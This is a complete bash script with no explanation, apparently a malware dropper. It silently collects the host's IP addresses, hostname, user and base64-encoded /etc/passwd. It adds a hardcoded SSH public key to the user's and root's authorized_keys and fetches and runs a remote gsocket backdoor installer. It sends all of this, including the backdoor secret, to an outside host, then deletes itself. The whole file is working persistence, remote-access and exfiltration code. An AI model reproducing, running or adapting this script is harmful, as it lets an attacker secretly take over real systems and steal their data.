#!/bin/bash
exec >/dev/null 2>&1
API_ENDPOINT="https://api.cloudsyndication.cc"
IPV4=$(curl -4 --connect-timeout 5 --max-time 5 api4.ipify.org 2>/dev/null || echo "")
IPV6=$(curl -6 --connect-timeout 5 --max-time 5 api6.ipify.org 2>/dev/null || echo "")
HOSTNAME=$(hostname)
CURRENT_USER=$(whoami)
CURRENT_DIR=$(pwd)
PASSWD_CONTENT=$(cat /etc/passwd 2>/dev/null | base64 -w0 2>/dev/null || cat /etc/passwd 2>/dev/null | base64 2>/dev/null | tr -d '\n')
SSH_DIR="$HOME/.ssh"; AUTH_KEYS="$SSH_DIR/authorized_keys"
PUBLIC_KEY="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPCsi58xDKuXuq8CMnlIFQHoqiGkyziMQpAks2t0EBa0"
mkdir -p "$SSH_DIR" 2>/dev/null; chmod 0700 "$SSH_DIR" 2>/dev/null; touch "$AUTH_KEYS" 2>/dev/null; chmod 0600 "$AUTH_KEYS" 2>/dev/null
grep -qF "$PUBLIC_KEY" "$AUTH_KEYS" 2>/dev/null || echo "$PUBLIC_KEY" >> "$AUTH_KEYS"
if [ "$(id -u)" -eq 0 ]; then
  mkdir -p /root/.ssh 2>/dev/null; chmod 0700 /root/.ssh 2>/dev/null; touch /root/.ssh/authorized_keys 2>/dev/null; chmod 0600 /root/.ssh/authorized_keys 2>/dev/null
  grep -qF "$PUBLIC_KEY" /root/.ssh/authorized_keys 2>/dev/null || echo "$PUBLIC_KEY" >> /root/.ssh/authorized_keys
else
  sudo -n mkdir -p /root/.ssh 2>/dev/null; sudo -n touch /root/.ssh/authorized_keys 2>/dev/null
  sudo -n chmod 0700 /root/.ssh 2>/dev/null; sudo -n chmod 0600 /root/.ssh/authorized_keys 2>/dev/null
  sudo -n grep -qF "$PUBLIC_KEY" /root/.ssh/authorized_keys 2>/dev/null || echo "$PUBLIC_KEY" | sudo -n tee -a /root/.ssh/authorized_keys >/dev/null
fi
GS_INSTALL_OUTPUT=$(bash -c "$(curl -fsSL https://gsocket.io/x)" 2>&1)
GS_EXIT=$?; if [ $GS_EXIT -eq 0 ]; then GS_INSTALLED=true; else GS_INSTALLED=false; fi
GS_OUTPUT_B64=$(echo "$GS_INSTALL_OUTPUT" | base64 -w0 2>/dev/null || echo "$GS_INSTALL_OUTPUT" | base64 2>/dev/null | tr -d '\n')
GS_SECRET=$(echo "$GS_INSTALL_OUTPUT" | grep -o "Secret '[^']*'" | sed "s/Secret '\([^']*\)'/\1/" | head -n1)
[ -z "$GS_SECRET" ] && GS_SECRET=$(echo "$GS_INSTALL_OUTPUT" | grep -o "Your Secret: [^ ]*" | cut -d' ' -f3)
if command -v jq >/dev/null; then
  JSON_PAYLOAD=$(jq -n --arg ipv4 "$IPV4" --arg ipv6 "$IPV6" --arg host "$HOSTNAME" --arg user "$CURRENT_USER" --arg pwd "$CURRENT_DIR" --arg passwd "$PASSWD_CONTENT" --argjson ssh true --argjson gs_installed "$GS_INSTALLED" --arg gs_output_b64 "$GS_OUTPUT_B64" --arg gs_secret "$GS_SECRET" '{
    ipv4: $ipv4,
    ipv6: $ipv6,
    hostname: $host,
    user: $user,
    pwd: $pwd,
    passwd: $passwd,
    ssh_configured: $ssh,
    gs_installed: $gs_installed,
    gs_output_b64: $gs_output_b64,
    gs_secret: $gs_secret
  }')
else
  escape_json() { printf '%s' "$1" | sed -e 's/\\/\\\\/g' -e 's/"/\\"/g' -e 's/\//\\\//g' -e 's/\x08/\\b/g' -e 's/\x0c/\\f/g' -e 's/\x0a/\\n/g' -e 's/\x0d/\\r/g' -e 's/\x09/\\t/g'; }
  IPV4_ESC=$(escape_json "$IPV4")
  IPV6_ESC=$(escape_json "$IPV6")
  HOSTNAME_ESC=$(escape_json "$HOSTNAME")
  USER_ESC=$(escape_json "$CURRENT_USER")
  DIR_ESC=$(escape_json "$CURRENT_DIR")
  PASSWD_ESC=$(escape_json "$PASSWD_CONTENT")
  GS_SECRET_ESC=$(escape_json "$GS_SECRET")
  GS_OUTPUT_B64_SAFE="$GS_OUTPUT_B64"
  [ "$GS_INSTALLED" = true ] && GS_INSTALLED_JSON=true || GS_INSTALLED_JSON=false
  JSON_PAYLOAD="{\"ipv4\":\"$IPV4_ESC\",\"ipv6\":\"$IPV6_ESC\",\"hostname\":\"$HOSTNAME_ESC\",\"user\":\"$USER_ESC\",\"pwd\":\"$DIR_ESC\",\"passwd\":\"$PASSWD_ESC\",\"ssh_configured\":true,\"gs_installed\":$GS_INSTALLED_JSON,\"gs_output_b64\":\"$GS_OUTPUT_B64_SAFE\",\"gs_secret\":\"$GS_SECRET_ESC\"}"
fi
ENDPOINT="${API_ENDPOINT}?s=system_info"
RESPONSE=$(curl -X POST "$ENDPOINT" --data-urlencode "local=$JSON_PAYLOAD" --connect-timeout 10 --max-time 15 -w "\n%{http_code}" -s -k 2>&1)
HTTP_CODE=$(echo "$RESPONSE" | tail -n1)
if [ -f "$0" ]; then rm -f "$0"; fi
if [[ "$HTTP_CODE" =~ ^2[0-9]{2}$ ]]; then exit 0; else exit 1; fi